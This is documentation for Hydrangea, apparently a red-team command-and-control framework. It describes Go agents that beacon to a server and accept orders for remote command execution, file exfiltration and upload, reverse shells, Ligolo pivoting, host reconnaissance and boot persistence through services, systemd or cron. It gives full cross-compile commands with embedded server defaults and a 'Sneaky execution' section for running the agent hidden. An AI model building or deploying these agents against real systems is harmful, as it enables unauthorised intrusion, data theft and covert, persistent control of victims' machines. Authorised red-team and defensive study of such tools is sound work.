# Hydrangea C2 — Agents (Go)

> This page explains how Hydrangea agents are built, how to embed server defaults (including TLS), cross‑compile, and how the agents behave on the wire once connected. It assumes you've read the Architecture page.

---

## 1) What an Agent Does

An *agent* is a lightweight Go binary that connects to the Hydrangea server, registers with a `client_id` and shared token, then waits for orders. It executes file and process operations locally and returns structured results or raw file bytes via the common **frame protocol** (length‑prefixed JSON header + optional payload).

Supported orders:

* `PING` → replies `PONG`.
* `LIST_DIR {path, req_id?}` → returns a JSON array of `{name, is_dir, bytes, mtime}` entries.
* `PULL_FILE {src_path, save_as}` → reads the file, sends a `FILE` frame with a `sha256` digest in the header.
* `PUSH_FILE {dest_path, src_name} + payload` → creates parent directories if needed, writes bytes to disk.
* `EXEC {cmd, shell, cwd, timeout, req_id}` → runs a process and returns `{rc, stdout, stderr}`.
* `SESSION_INFO {req_id}` → returns platform/user/host/runtime info.
* `REVERSE_SHELL {controller_addr}` → starts a reverse shell to the provided `host:port`.
* `PORT_FORWARD {filename, connect_args}` → launches a previously uploaded Ligolo agent binary.

**Path policy:** absolute paths are always honored. Relative paths are resolved against the agent's configured *root base* (runtime flag or compile‑time default). Relative paths that escape the root via `..` are rejected.

---

## 2) Building the Go Agent

The Go agent is a single binary compiled from `client/go/main.go`. At build time you can **embed server defaults** using Go linker flags (`-ldflags -X ...`). At runtime, flags can override these defaults.

### 2.1 Prerequisites

* Go 1.23+ (toolchain 1.24.6 declared in `go.mod`)
* `golang.org/x/sys` (single external dependency, managed by `go.mod`)

### 2.2 Direct build with Go

**Basic local build (current OS/arch):**

```bash
# From client/go/
CGO_ENABLED=0 go build -trimpath \
  -ldflags "-s -w \
    -X 'main.DefaultServerHost=10.0.0.5' \
    -X 'main.DefaultServerPort=9000' \
    -X 'main.DefaultAuthToken=REPLACE_ME' \
    -X 'main.DefaultClientID=' \
    -X 'main.DefaultRootBase=.' \
    -X 'main.DefaultTLSEnabled=true' \
    -X 'main.DefaultTLSFingerprint=aabbcc...'" \
  -o hydrangea-client .
```

Notes:

* Leave `DefaultClientID` empty to auto‑use the host's hostname at runtime.
* `DefaultRootBase` controls where **relative** paths resolve; absolute paths are unaffected.
* Omit `DefaultTLSEnabled` / `DefaultTLSFingerprint` (or set to `false` / `""`) for plain TCP.
* Setting `DefaultTLSFingerprint` to a non-empty value implicitly enables TLS even if `DefaultTLSEnabled` is `false`.

**Cross‑compile examples:**

```bash
# Linux amd64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath \
  -ldflags "-s -w \
    -X 'main.DefaultServerHost=10.0.0.5' \
    -X 'main.DefaultServerPort=9000' \
    -X 'main.DefaultAuthToken=REPLACE_ME' \
    -X 'main.DefaultClientID=' \
    -X 'main.DefaultRootBase=/opt/hydrangea' \
    -X 'main.DefaultTLSEnabled=true' \
    -X 'main.DefaultTLSFingerprint=aabbcc...'" \
  -o build/hydrangea-client-linux-amd64 .

# Linux arm64
CGO_ENABLED=0 GOOS=linux GOARCH=arm64 go build -trimpath \
  -ldflags "-s -w \
    -X 'main.DefaultServerHost=10.0.0.5' \
    -X 'main.DefaultServerPort=9000' \
    -X 'main.DefaultAuthToken=REPLACE_ME' \
    -X 'main.DefaultClientID=' \
    -X 'main.DefaultRootBase=/opt/hydrangea' \
    -X 'main.DefaultTLSEnabled=true' \
    -X 'main.DefaultTLSFingerprint=aabbcc...'" \
  -o build/hydrangea-client-linux-arm64 .

# Windows amd64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath \
  -ldflags "-s -w \
    -X main.DefaultServerHost=10.0.0.5 \
    -X main.DefaultServerPort=9000 \
    -X main.DefaultAuthToken=REPLACE_ME \
    -X main.DefaultClientID= \
    -X 'main.DefaultRootBase=C:\\Hydrangea' \
    -X main.DefaultTLSEnabled=true \
    -X main.DefaultTLSFingerprint=aabbcc..." \
  -o build/hydrangea-client-windows-amd64.exe .
```

**Run‑time overrides** (flags take precedence over embedded defaults):

```bash
./hydrangea-client \
  --server 10.0.0.5 --port 9000 \
  --auth-token REPLACE_ME \
  --client-id lab-laptop \
  --root /var/tmp \
  --tls \
  --tls-fingerprint AA:BB:CC:...
```

### 2.3 Building via the REPL wrapper

The controller builds agents directly from the REPL:

```
# Plain TCP agent
>> build-client --server-host 127.0.0.1 --server-port 9000 --build-auth-token supersecret

# TLS agent (bake in fingerprint from the server banner)
>> build-client --server-host 10.0.0.5 --server-port 9000 --build-auth-token supersecret \
     --build-tls --build-tls-fingerprint AA:BB:CC:... \
     --os linux --os windows --arch amd64
```

The wrapper sets `CGO_ENABLED=0` and `-trimpath`, injects all six `-X main.Default*` flags, and emits binaries named `hydrangea-client-<os>-<arch>[.exe]` into the output folder (default `./dist`). The output path is resolved to an absolute path before changing into the Go source tree, so relative `--out` paths always work correctly from any directory.

---

## 3) Agent Behavior & Frame Protocol

### 3.1 Startup & Registration

1. Parse flags (runtime flags override embedded defaults).
2. If `DefaultClientID` is empty or `"default-hydrangea-beacon"`, fall back to the machine hostname.
3. Dial the server (`host:port`), plain TCP or TLS depending on flags.
4. Send a `REGISTER` frame: `{type:"REGISTER", client_id, token}`.
5. Expect a `REGISTERED` frame; otherwise exit with an error.
6. Enter the order loop. On disconnect, reconnect with jitter: 2–5 s on error, 1–2 s on clean close.

### 3.2 Frame protocol

```
uint32_be   header_len          (big-endian)
bytes       header_json (UTF-8)
bytes       payload (optional, exactly header["size"] bytes)
```

* Each frame has a `type` field (`PING`, `EXEC`, `FILE`, etc.).
* For request/response flows, orders carry a `req_id` that the agent echoes in the `RESULT_*` frame so the server can correlate.
* Frame limits: header ≤ 64 KB, payload ≤ 256 MB.

### 3.3 Orders & Handlers

**PING → PONG**

Liveness check. No payload. The agent echoes back `req_id` if present.

**LIST\_DIR {path, req\_id?} → RESULT\_LIST\_DIR**

Resolve `path` via the path policy, read the directory, return:

```json
[{"name":"file.txt","is_dir":false,"bytes":1234,"mtime":1714000000}, ...]
```

**PULL\_FILE {src\_path, save\_as} → FILE**

Read bytes from `src_path`, compute SHA-256, send:

```
FILE header: {src_path, save_as, sha256: "<hex>"}
payload:     raw file bytes
```

The server saves to absolute `save_as` verbatim, or into `server_storage/<client_id>/` when `save_as` is relative.

**PUSH\_FILE {dest\_path, src\_name} + payload → LOG**

Create parent directories, write bytes, log a success message back to the server.

**EXEC {cmd, shell, cwd, timeout, req\_id} → RESULT\_EXEC**

Two modes:

* `shell=true`: executes through the platform shell — `cmd.exe /C <cmd>` on Windows, `/bin/sh -lc <cmd>` on Unix.
* `shell=false`: `cmd` can be a JSON array (`["ls","-la"]`) or a string split by a quote-aware tokenizer (respects single/double quotes so paths with spaces work).

Optional `cwd` is resolved through the path policy. Returns:

```json
{"rc": 0, "stdout": "...", "stderr": "..."}
```

`rc = -1` on timeout or process start failure; `stderr` will contain the reason.

**SESSION\_INFO {req\_id} → RESULT\_SESSION\_INFO**

Returns a JSON payload with: `platform`, `system`, `version` (Go runtime), `machine`, `pid`, `user`, `cwd`, `hostname`, `root`, `executable`.

**REVERSE\_SHELL {controller\_addr} → LOG**

Dials `controller_addr` (10 s timeout). On success, spawns a shell in a background goroutine and sends back a LOG frame so the C2 connection remains live. The shell I/O is bound directly to the reverse socket:

* Unix: `/bin/sh -i` with `Setsid` (new session, detached from tty).
* Windows: `cmd.exe` with `CREATE_NEW_PROCESS_GROUP`.

> **Important:** start your listener *before* issuing this command — the agent dials immediately.

**PORT\_FORWARD {filename, connect\_args} → LOG**

Locates a previously pushed binary (`filename` resolved against root), sets executable permissions on Unix, then launches it as `<binary> --connect <connect_args>` detached in the background. The process is released immediately so the agent loop continues.

### 3.4 Path Resolution Policy

| Path type | Resolution |
|---|---|
| Absolute (`/etc/hosts`, `C:\Windows\...`) | Used verbatim |
| Relative | Joined to the agent's root base |
| Relative with `..` escaping root | **Rejected** with an error |

---

## 4) TLS Support

The agent supports optional TLS with manual certificate fingerprint pinning. No CA chain is validated — trust is established solely by the SHA-256 digest of the server's leaf certificate DER encoding.

```bash
# Server: start with TLS (prints fingerprint on startup)
poetry run hydrangea-server --ports 9000 --auth-token secret --tls-auto

# Agent built with TLS pinning (fingerprint from server banner)
>> build-client --build-tls --build-tls-fingerprint AA:BB:CC:...

# Or at runtime:
./hydrangea-client --tls --tls-fingerprint AA:BB:CC:...
```

Fingerprint format accepts both plain hex (`aabbcc…`) and colon-separated (`AA:BB:CC:…`).

---

## 5) Misc Features

### debug

Print the current connection configuration and exit. Useful to verify what was baked in at build time.

```bash
$ ./hydrangea-client -debug
Server: 127.0.0.1
Port: 9000
Auth Token: secret
Client ID: default
Root: .
```

### device-info

Gather detailed system information from the current host and exit. Useful for quick reconnaissance after deploying a beacon. Collected fields:

* **All platforms:** hostname, OS, architecture, Go version, user (UID, username, home dir), PID, executable path, cwd, non-loopback network interfaces (name, MAC, IPv4, IPv6).
* **Windows:** admin privilege check, Windows version (`ver`), logged-in users (`query user`).
* **Linux:** root check, distro name/version (`/etc/os-release`), kernel version (`uname -r`), CPU model + count (`/proc/cpuinfo`), memory total/free (`/proc/meminfo`), logged-in users (`who`).

```bash
$ ./hydrangea-client -device-info
=== Device Information ===
Hostname: lab-box
OS: linux
Architecture: amd64
...
=== Network Interfaces ===
Interface: eth0
  MAC Address: 00:11:22:33:44:55
  IPv4: 192.168.1.42
...
=== Linux System Information ===
Running as root: false
NAME="Ubuntu"
VERSION="22.04.3 LTS (Jammy Jellyfish)"
Kernel Version: 5.15.0-88-generic
CPU: Intel(R) Core(TM) i7-8750H CPU @ 2.20GHz (x12)
MemTotal:       16384000 kB
...
```

### persist

Install system persistence and exit. The agent bakes the current connection parameters (including TLS flags if enabled) into the persistence entry so it reconnects correctly after a reboot.

Priority order (tries service first, falls back to scheduler):

| Platform | Method 1 (preferred) | Method 2 (fallback) |
|---|---|---|
| Windows | Windows Service (`sc.exe create … start= auto`) | Scheduled Task (`schtasks /SC ONSTART`) |
| Linux | systemd unit (`/etc/systemd/system/hydrangea.service`) | cron `@reboot` entry |

Both methods require elevated privileges.

```bash
# Persist with build parameters (including TLS if baked in)
$ ./hydrangea-client --persist

# Override parameters at persist-time
$ ./hydrangea-client --server 10.0.0.5 --auth-token NewToken --tls --persist
```

### test-connection

Perform a single `REGISTER` handshake and exit cleanly. The agent connects with a randomised `test-connection-<N>` client ID that the server recognises and acknowledges without storing a session.

```bash
# Test with build parameters
$ ./hydrangea-client --test-connection

# Test with overridden parameters
$ ./hydrangea-client --server 10.0.0.5 --port 9000 --auth-token secret --tls --test-connection
# Output on success: "Connection test successful!"
# Exit code 0 on success, 1 on failure
```

---

## 6) Operational Guidance

### Sneaky execution

**Unix:**

```bash
nohup ./hydrangea-client --port 9000 --root "$HOME" --client-id myhost \
  > /tmp/.hyd.log 2>&1 & disown

setsid -f ./hydrangea-client --port 9000 --root "$HOME" --client-id myhost \
  > /tmp/.hyd.log 2>&1

# Verify
pgrep -fl hydrangea-client
tail -f /tmp/.hyd.log

# Stop
pkill -f hydrangea-client
```

**Windows (CMD):**

```cmd
set EXE=C:\path\to\hydrangea-client-windows-amd64.exe
start "" /min "%EXE%" --port 9000 --root "%USERPROFILE%" --client-id myhost

REM Verify
tasklist | findstr /i hydrangea

REM Stop
taskkill /IM hydrangea-client-windows-amd64.exe /F
```

**Windows (PowerShell):**

```powershell
Start-Process "C:\path\to\hydrangea-client-windows-amd64.exe" `
  -ArgumentList '--port 9000 --root "$HOME" --client-id myhost' `
  -WindowStyle Hidden
```

---

## 7) Troubleshooting

* **Registration failed:** verify host/port reachability and token match; check server logs.
* **TLS fingerprint mismatch:** copy the fingerprint exactly from the server startup banner; both `AA:BB:…` and `aabb…` formats are accepted.
* **TLS connection refused on plain server:** ensure the server was also started with `--tls-auto` or `--tls-cert/--tls-key`; a TLS client connecting to a plain-TCP server will fail immediately.
* **File writes failing:** confirm destination directories are writable; check that the path resolved to the expected absolute path.
* **EXEC quoting issues:** prefer `--command '["cmd","arg with spaces"]'` (JSON array) over a plain string in non-shell mode.
* **Windows backslash paths in ldflags:** escape backslashes — `C:\\Hydrangea`, not `C:\Hydrangea`.
* **Port-forward: binary not found:** the Ligolo agent must be pushed (`push`) before `port-forward` is issued; it must land under the agent's root.